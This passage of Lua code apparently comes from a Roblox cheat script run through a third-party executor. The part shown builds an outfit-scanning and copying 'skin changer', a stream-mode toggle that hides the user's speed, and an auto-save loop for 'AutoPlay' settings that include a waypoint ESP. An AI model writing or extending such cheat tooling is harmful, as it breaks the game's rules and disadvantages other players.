        clearBtn.Text = "CLEAR"
        clearBtn.TextColor3 = Color3.fromRGB(255, 110, 110)
        clearBtn.Font = Enum.Font.GothamBold
        clearBtn.TextSize = 10
        clearBtn.AutoButtonColor = false
        corner(clearBtn, 4)
        stroke(clearBtn, BORDER)

        restoreBtn.MouseButton1Click:Connect(function()
            local ok, err = restoreOutfit()
            restoreBtn.Text = ok and "RESTORED" or ("FAILED: " .. tostring(err))
            task.delay(1.5, function() restoreBtn.Text = "RESTORE MY OUTFIT" end)
        end)

        -- ============================================================
        -- OUTFIT CARDS
        -- ============================================================
        local function allOutfits()
            local seen, list = {}, {}
            for _, o in ipairs(Outfits) do
                local s = o.sig
                if s and not seen[s] then seen[s] = true end
                table.insert(list, o)
            end
            for _, o in ipairs(SavedOutfits) do
                local s = o.sig
                if s and not seen[s] then
                    seen[s] = true
                    table.insert(list, o)
                end
            end
            return list
        end

        local function favouriteOutfits()
            local out = {}
            for _, o in ipairs(allOutfits()) do
                if o.sig and FavouriteSigs[o.sig] then table.insert(out, o) end
            end
            return out
        end

        local refreshAll

        local function outfitViewport(parent, o)
            local vp = Instance.new("ViewportFrame", parent)
            vp.Size = UDim2.new(1, -12, 0, 86)
            vp.Position = UDim2.fromOffset(6, 6)
            vp.BackgroundColor3 = CARD_BG
            vp.BorderSizePixel = 0
            vp.Ambient = Color3.fromRGB(190, 190, 190)
            vp.LightColor = Color3.fromRGB(255, 255, 255)
            vp.LightDirection = Vector3.new(-0.4, -1, -0.6)
            corner(vp, 4)

            local model = nil
            local ok = pcall(function() model = resolveSourceModel(o) end)
            if not ok or not model then
                local ph = label(vp, "no preview", 10, BORDER2)
                ph.Size = UDim2.new(1, 0, 1, 0)
                ph.TextXAlignment = Enum.TextXAlignment.Center
                return vp
            end

            local clone
            pcall(function() clone = model:Clone() end)
            if not clone then
                local ph = label(vp, "preview error", 10, BORDER2)
                ph.Size = UDim2.new(1, 0, 1, 0)
                ph.TextXAlignment = Enum.TextXAlignment.Center
                return vp
            end
            for _, d in ipairs(clone:GetDescendants()) do
                if d:IsA("BasePart") then
                    d.Anchored = false
                    d.CanCollide = false
                    d.Transparency = math.min(d.Transparency, 1)
                elseif d:IsA("Script") or d:IsA("LocalScript") or d:IsA("ModuleScript") then
                    d:Destroy()
                elseif d:IsA("Humanoid") then
                    pcall(function() d.DisplayDistanceType = Enum.HumanoidDisplayDistanceType.None end)
                elseif d:IsA("BillboardGui") or d:IsA("SurfaceGui") or d:IsA("ParticleEmitter")
                    or d:IsA("Animator") or d:IsA("Sound") then
                    d:Destroy()
                end
            end

            -- poseRig simplified
            local jointsByPart0 = {}
            for _, d in ipairs(clone:GetDescendants()) do
                if (d:IsA("Motor6D") or d:IsA("Weld")) and d.Part0 and d.Part1 and d.Part0 ~= d.Part1 then
                    jointsByPart0[d.Part0] = jointsByPart0[d.Part0] or {}
                    table.insert(jointsByPart0[d.Part0], d)
                end
            end
            local root = clone:FindFirstChild("HumanoidRootPart") or clone:FindFirstChild("LowerTorso") or clone:FindFirstChild("Torso") or clone:FindFirstChild("UpperTorso") or clone.PrimaryPart
            if root then
                root.CFrame = CFrame.new()
                local done = { [root] = true }
                local queue = { root }
                local head = 1
                while head <= #queue do
                    local p0 = queue[head]
                    head = head + 1
                    for _, j in ipairs(jointsByPart0[p0] or {}) do
                        local p1 = j.Part1
                        if p1 and not done[p1] then
                            done[p1] = true
                            pcall(function() p1.CFrame = p0.CFrame * j.C0 * j.C1:Inverse() end)
                            table.insert(queue, p1)
                        end
                    end
                end
                for _, d in ipairs(clone:GetDescendants()) do
                    if d:IsA("BasePart") then d.Anchored = true end
                end
            end

            clone.Parent = vp

            local cam = Instance.new("Camera", vp)
            cam.FieldOfView = 40
            vp.CurrentCamera = cam

            task.defer(function()
                local okc = pcall(function()
                    local minV, maxV
                    for _, d in ipairs(clone:GetDescendants()) do
                        if d:IsA("BasePart") and d.Transparency < 1 and d.Name ~= "HumanoidRootPart" then
                            local c, s = d.Position, d.Size * 0.5
                            local lo, hi = c - s, c + s
                            minV = minV and Vector3.new(math.min(minV.X, lo.X), math.min(minV.Y, lo.Y), math.min(minV.Z, lo.Z)) or lo
                            maxV = maxV and Vector3.new(math.max(maxV.X, hi.X), math.max(maxV.Y, hi.Y), math.max(maxV.Z, hi.Z)) or hi
                        end
                    end
                    local center, size
                    if minV and maxV then
                        center = (minV + maxV) * 0.5
                        size = maxV - minV
                    else
                        local cf, s = clone:GetBoundingBox()
                        center, size = cf.Position, s
                    end
                    local maxDim = math.max(size.X, size.Y, size.Z)
                    local dist = (maxDim / (2 * math.tan(math.rad(cam.FieldOfView / 2)))) * 1.15
                    cam.CFrame = CFrame.new(center - Vector3.new(0, 0, dist), center)
                end)
                if not okc then
                    cam.CFrame = CFrame.new(Vector3.new(0, 3, -12), Vector3.new(0, 3, 0))
                end
            end)

            return vp
        end

        local function makeOutfitCard(parent, o, i)
            local card = Instance.new("TextButton", parent)
            card.BackgroundColor3 = BG
            card.BorderSizePixel = 0
            card.AutoButtonColor = false
            card.Text = ""
            card.LayoutOrder = i
            corner(card, 6)
            local cs = stroke(card, BORDER)

            local star = Instance.new("TextButton", card)
            star.Name = "StarToggle"
            star.Size = UDim2.fromOffset(22, 22)
            star.Position = UDim2.new(1, -28, 0, 4)
            star.BackgroundTransparency = 1
            star.Text = (o.sig and FavouriteSigs[o.sig]) and "★" or "☆"
            star.TextColor3 = Color3.new(1, 1, 1)
            star.TextSize = 16
            star.ZIndex = 10
            star.MouseButton1Click:Connect(function()
                local sig = o.sig
                if not sig then
                    sig = outfitSignature(o.items, o.body)
                    o.sig = sig
                end
                FavouriteSigs[sig] = (not FavouriteSigs[sig]) or nil
                star.Text = FavouriteSigs[sig] and "★" or "☆"
                saveFavourites()
                if FavouriteSigs[sig] then
                    saveResults()
                end
                if refreshAll then refreshAll() end
            end)

            outfitViewport(card, o)

            local nameL = label(card, o.name, 9, WHITE, true)
            nameL.Position = UDim2.fromOffset(4, 94)
            nameL.Size = UDim2.new(1, -8, 0, 14)
            nameL.TextTruncate = Enum.TextTruncate.AtEnd

            local wear = Instance.new("TextButton", card)
            wear.Size = UDim2.new(1, -8, 0, 18)
            wear.Position = UDim2.new(0, 4, 1, -22)
            wear.BackgroundColor3 = CARD_BG
            wear.Text = "WEAR"
            wear.TextColor3 = WHITE
            wear.Font = Enum.Font.GothamBold
            wear.TextSize = 9
            wear.AutoButtonColor = false
            wear.ZIndex = 5
            corner(wear, 4)
            stroke(wear, BORDER2)

            local function doWear()
                if wear.Text ~= "WEAR" then return end
                wear.Text = "..."
                task.spawn(function()
                    local callOk, ok, applied, failed, err = pcall(wearOutfit, o)
                    if callOk and ok then
                        wear.Text = "ON"
                        pcall(function() cs.Color = Color3.fromRGB(120, 220, 150) end)
                    else
                        local reason = callOk and err or ok
                        warn("[ENVY WEAR] " .. tostring(reason or "unknown error"))
                        wear.Text = "ERR"
                    end
                    task.delay(1.5, function()
                        if wear.Parent then wear.Text = "WEAR" end
                        pcall(function() cs.Color = BORDER end)
                    end)
                end)
            end

            wear.MouseButton1Click:Connect(doWear)
            card.MouseButton1Click:Connect(doWear)
            return card
        end

        local function clearGrid(frame)
            for _, c in ipairs(frame:GetChildren()) do
                if c:IsA("Frame") or c:IsA("TextButton") then c:Destroy() end
            end
        end

        local function renderOutfits()
            clearGrid(outfitFrame)
            for i, o in ipairs(Outfits) do
                makeOutfitCard(outfitFrame, o, i)
            end
        end

        renderFavourites = function()
            clearGrid(favFrame)
            local favs = favouriteOutfits()
            favEmpty.Visible = (#favs == 0)
            for i, o in ipairs(favs) do
                makeOutfitCard(favFrame, o, i)
            end
        end

        refreshAll = function()
            pcall(renderOutfits)
            pcall(renderFavourites)
        end

        outfitSaveBtn.MouseButton1Click:Connect(function()
            local ok, where = saveResults()
            outfitSaveBtn.Text = ok and ("SAVED " .. #Outfits .. " OUTFITS") or ("FAILED: " .. tostring(where))
            task.delay(1.5, function() outfitSaveBtn.Text = "SAVE OUTFITS TO FILE" end)
        end)

        onOutfitsTab = function()
            if LibraryLoaded then return end
            local ok, added = loadLibrary()
            if ok then
                renderOutfits()
                if type(added) == "number" and added > 0 then
                    outfitSaveBtn.Text = "LOADED " .. added .. " SAVED"
                    task.delay(2, function() outfitSaveBtn.Text = "SAVE OUTFITS TO FILE" end)
                end
            end
        end

        local clearArmed = false
        clearBtn.MouseButton1Click:Connect(function()
            if not clearArmed then
                clearArmed = true
                clearBtn.Text = "SURE?"
                task.delay(3, function()
                    if clearArmed then clearArmed = false; clearBtn.Text = "CLEAR" end
                end)
                return
            end
            clearArmed = false

            local keptEntries, keptSigs, keptFiles = {}, {}, {}
            for _, o in ipairs(SavedOutfits) do
                local sig = o.sig
                if sig and FavouriteSigs[sig] and not keptSigs[sig] then
                    keptSigs[sig] = true
                    table.insert(keptEntries, o)
                    local okKey, key = pcall(sigKey, sig, o.name)
                    if okKey and key then keptFiles[tostring(key) .. ".json"] = true end
                end
            end

            Outfits = {}
            SavedOutfits = {}
            OutfitSigs = {}
            EntryBySig = {}
            LibraryLoaded = false

            for _, o in ipairs(keptEntries) do
                OutfitSigs[o.sig] = true
                EntryBySig[o.sig] = o
                table.insert(SavedOutfits, o)
                table.insert(Outfits, o)
            end

            local base = SAVE_FOLDER .. "/place_" .. tostring(game.PlaceId)
            local targets = { LIB_PATH, INDEX_PATH, base .. ".json", base .. "_ids.txt", base .. "_detailed.txt", base .. "_outfits.txt" }
            if listfiles and isfolder and isfolder(OUTFIT_DIR) then
                pcall(function()
                    for _, p in ipairs(listfiles(OUTFIT_DIR)) do
                        if p:sub(-5) == ".json" then
                            local fileName = p:match("([^/\\]+)$") or p
                            if not keptFiles[fileName] then table.insert(targets, p) end
                        end
                    end
                end)
            end
            local deleted = 0
            for _, path in ipairs(targets) do
                local exists = true
                if isfile then
                    local okC, res = pcall(isfile, path)
                    exists = okC and res
                end
                if exists and delfile then
                    if pcall(delfile, path) then deleted = deleted + 1 end
                elseif exists and writefile then
                    pcall(writefile, path, "")
                    deleted = deleted + 1
                end
            end

            if #keptEntries > 0 then pcall(saveOutfitFiles, keptEntries) end

            renderOutfits()
            if renderFavourites then pcall(renderFavourites) end
            clearBtn.Text = "CLEARED (" .. deleted .. ")"
            task.delay(2, function() clearBtn.Text = "CLEAR" end)
        end)

        -- RESULTS list
        local function clearList()
            for _, c in ipairs(listFrame:GetChildren()) do
                if c:IsA("Frame") then c:Destroy() end
            end
        end

        local renderResults = function()
            clearList()
            if #Results == 0 then
                local empty = Instance.new("Frame", listFrame)
                empty.Size = UDim2.new(1, 0, 0, 30)
                empty.BackgroundTransparency = 1
                return
            end

            for i, r in ipairs(Results) do
                local row = Instance.new("Frame", listFrame)
                row.Size = UDim2.new(1, 0, 0, 36)
                row.BackgroundColor3 = BG
                row.BorderSizePixel = 0
                row.LayoutOrder = i
                corner(row, 4)
                stroke(row, BORDER)

                local idL = label(row, "rbxassetid://" .. r.id, 11, WHITE, true)
                idL.Position = UDim2.fromOffset(6, 2)
                idL.Size = UDim2.new(1, -60, 0, 16)

                local metaL = label(row, r.source .. "  —  " .. r.path, 9, DIM)
                metaL.Position = UDim2.fromOffset(6, 18)
                metaL.Size = UDim2.new(1, -60, 0, 14)
                metaL.TextTruncate = Enum.TextTruncate.AtEnd

                local cp = Instance.new("TextButton", row)
                cp.Size = UDim2.fromOffset(44, 18)
                cp.Position = UDim2.new(1, -52, 0, 9)
                cp.BackgroundColor3 = CARD_BG
                cp.Text = "COPY"
                cp.TextColor3 = DIM
                cp.Font = Enum.Font.GothamBold
                cp.TextSize = 9
                cp.AutoButtonColor = false
                corner(cp, 4)
                stroke(cp, BORDER)
                cp.MouseButton1Click:Connect(function()
                    local setclip = setclipboard or toclipboard or (syn and syn.set_clipboard)
                    if setclip then setclip(r.id) end
                    cp.Text = "OK"
                    task.delay(0.8, function() if cp.Parent then cp.Text = "COPY" end end)
                end)
            end
        end

        copyBtn.MouseButton1Click:Connect(function()
            local out = {}
            for _, r in ipairs(Results) do table.insert(out, r.id) end
            local setclip = setclipboard or toclipboard or (syn and syn.set_clipboard)
            if setclip then setclip(table.concat(out, "\n")) end
            copyBtn.Text = "COPIED " .. #out .. " IDS"
            task.delay(1, function() copyBtn.Text = "COPY ALL IDS" end)
        end)

        saveBtn.MouseButton1Click:Connect(function()
            local ok, where = saveResults()
            saveBtn.Text = ok and ("SAVED " .. #Results) or ("FAILED: " .. tostring(where))
            task.delay(1.5, function() saveBtn.Text = "SAVE TO FILE" end)
        end)

        local scanning = false
        scanBtn.MouseButton1Click:Connect(function()
            if scanning then return end
            scanning = true
            scanBtn.Text = "SCANNING..."
            scanStroke.Color = WHITE

            task.spawn(function()
                local ok, err = pcall(function()
                    scan(function(scanned, found)
                        -- status update optional
                    end)
                end)
                if not ok then
                    -- error
                else
                    local saved, where = saveResults()
                    if saved then
                        -- success
                    end
                end
                renderResults()
                renderOutfits()
                scanBtn.Text = tostring(#Outfits) .. " outfits scanned"
                task.delay(2, function() scanBtn.Text = "SCAN" end)
                scanStroke.Color = BORDER2
                scanning = false
            end)
        end)

        -- AUTO-LOAD saved outfits on startup
        task.spawn(function()
            local ok, added = pcall(loadLibrary)
            if not ok then return end
            pcall(renderOutfits)
            if type(added) == "number" and added > 0 then
                outfitSaveBtn.Text = "LOADED " .. added .. " SAVED"
                task.delay(2.5, function() outfitSaveBtn.Text = "SAVE OUTFITS TO FILE" end)
            end
        end)

        setTab("SCAN")
        renderResults()
    end

    -- Build the skin changer UI inside scContainer
    buildSkinChanger(scContainer)
end


-- =====================================================
-- STREAM MODE FLOATING TAB
-- Hides player speed numbers / billboards while enabled
-- =====================================================
do
	local STREAM_FILE = "RyukStreamMode.txt"
	local function loadStream()
		local ok, v = pcall(function()
			if isfile and readfile and isfile(STREAM_FILE) then return readfile(STREAM_FILE) end
		end)
		return ok and v == "ON"
	end
	local function saveStream(on)
		if writefile then pcall(writefile, STREAM_FILE, on and "ON" or "OFF") end
	end
	_G.RyukStreamMode = loadStream()
	local Players = game:GetService("Players")
	local UIS = game:GetService("UserInputService")
	local lp = Players.LocalPlayer
	local pg = lp:WaitForChild("PlayerGui")
	local old = pg:FindFirstChild("RyukStreamModeGui"); if old then old:Destroy() end

	local gui = Instance.new("ScreenGui")
	gui.Name = "RyukStreamModeGui"; gui.ResetOnSpawn = false
	gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling; gui.DisplayOrder = 999
	gui.Parent = pg

	local tab = Instance.new("Frame", gui)
	tab.Size = UDim2.new(0, 184, 0, 44)
	tab.Position = UDim2.new(0, 20, 0.5, -22)
	tab.BackgroundColor3 = Color3.fromRGB(18, 18, 22)
	tab.BorderSizePixel = 0; tab.Active = true
	Instance.new("UICorner", tab).CornerRadius = UDim.new(0, 10)
	local st = Instance.new("UIStroke", tab); st.Color = Color3.fromRGB(255, 90, 160); st.Thickness = 1.5

	local btn = Instance.new("TextButton", tab)
	btn.Size = UDim2.new(1, -46, 1, -12); btn.Position = UDim2.new(0, 6, 0, 6)
	btn.BackgroundColor3 = Color3.fromRGB(40, 40, 48); btn.AutoButtonColor = true
	btn.Font = Enum.Font.GothamBold; btn.TextSize = 14
	btn.TextColor3 = Color3.fromRGB(255, 255, 255)
	btn.Text = "STREAM MODE: OFF"
	Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 8)

	-- close (X) button + envy-style minimize bubble
	local closeX = Instance.new("TextButton", tab)
	closeX.Size = UDim2.fromOffset(28, 28); closeX.Position = UDim2.new(1, -34, 0, 8)
	closeX.BackgroundColor3 = Color3.fromRGB(40, 40, 48); closeX.AutoButtonColor = false
	closeX.Text = "X"; closeX.Font = Enum.Font.GothamBold; closeX.TextSize = 12
	closeX.TextColor3 = Color3.fromRGB(170, 170, 180)
	Instance.new("UICorner", closeX).CornerRadius = UDim.new(0, 6)

	local mini = Instance.new("TextButton", gui)
	mini.Name = "StreamMini"
	mini.Size = UDim2.fromOffset(46, 34); mini.Position = UDim2.new(0, 20, 0.5, 30)
	mini.BackgroundColor3 = Color3.fromRGB(18, 18, 22); mini.BorderSizePixel = 0
	mini.Text = "S"; mini.TextColor3 = Color3.fromRGB(255, 255, 255)
	mini.Font = Enum.Font.GothamBlack; mini.TextSize = 18
	mini.AutoButtonColor = false; mini.Visible = false; mini.Active = true; mini.Draggable = true
	Instance.new("UICorner", mini).CornerRadius = UDim.new(0, 10)
	local miniStroke = Instance.new("UIStroke", mini); miniStroke.Color = Color3.fromRGB(255, 90, 160); miniStroke.Thickness = 1.5

	local function setMinimized(state)
		tab.Visible = not state
		mini.Visible = state
	end
	closeX.MouseButton1Click:Connect(function() setMinimized(true) end)
	mini.MouseButton1Click:Connect(function() setMinimized(false) end)

	-- Stream mode only hides YOUR speed. Everyone else's speed stays visible.
	local function showBillboards()
		for _, p in ipairs(Players:GetPlayers()) do
			local head = p.Character and p.Character:FindFirstChild("Head")
			local bb = head and head:FindFirstChild("SpeedBillboard")
			if bb then bb.Enabled = true end
		end
	end

	local function refresh()
		local on = _G.RyukStreamMode
		btn.Text = on and "STREAM MODE: ON" or "STREAM MODE: OFF"
		btn.BackgroundColor3 = on and Color3.fromRGB(255, 90, 160) or Color3.fromRGB(40, 40, 48)
		showBillboards()
		mini.TextColor3 = on and Color3.fromRGB(255, 90, 160) or Color3.fromRGB(255, 255, 255)
		if _G.RyukRefreshSpeedBoxes then pcall(_G.RyukRefreshSpeedBoxes) end
		if mobBtnRefs and mobBtnRefs.streamMode then pcall(mobBtnRefs.streamMode, on) end
		saveStream(on)
	end

	-- drag support (mouse + touch)
	local dragging, dragStart, startPos, moved = false, nil, nil, false
	btn.InputBegan:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			dragging, moved, dragStart, startPos = true, false, i.Position, tab.Position
		end
	end)
	UIS.InputChanged:Connect(function(i)
		if dragging and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
			local d = i.Position - dragStart
			if d.Magnitude > 6 then moved = true end
			tab.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
		end
	end)
	UIS.InputEnded:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			dragging = false
		end
	end)
	btn.MouseButton1Click:Connect(function()
		if moved then return end
		_G.RyukStreamMode = not _G.RyukStreamMode
		refresh()
	end)
	_G.RyukToggleStreamMode = function()
		_G.RyukStreamMode = not _G.RyukStreamMode
		refresh()
	end
	refresh()
end

-- ============================================================
-- AUTO PLAY SETTINGS AUTO-SAVE (saves after every change)
-- ============================================================
task.spawn(function()
	local function snap()
		local AP = State.AutoPlay or {}
		local parts = {
			tostring(Keys.autoPlay and Keys.autoPlay.Name), tostring(State.autoPlaySide), tostring(State.autoPlayMode),
			tostring(State.autoPlayAutoToggle), tostring(State.autoPlayWaypointESP), tostring(AP.cooldown),
		}
		if type(AP.offsets) == "table" then
			local names = {}
			for k in pairs(AP.offsets) do table.insert(names, tostring(k)) end
			table.sort(names)
			for _, k in ipairs(names) do
				local o = AP.offsets[k]
				if type(o) == "table" then
					table.insert(parts, k..":"..tostring(o.x)..","..tostring(o.y)..","..tostring(o.z))
				end
			end
		end
		return table.concat(parts, "|")
	end
	task.wait(3) -- let config finish loading first
	local last = snap()
	while true do
		task.wait(0.5)
		local ok, cur = pcall(snap)
		if ok and cur ~= last then
			last = cur
			if saveConfig then pcall(saveConfig, true) end
		end
	end
end)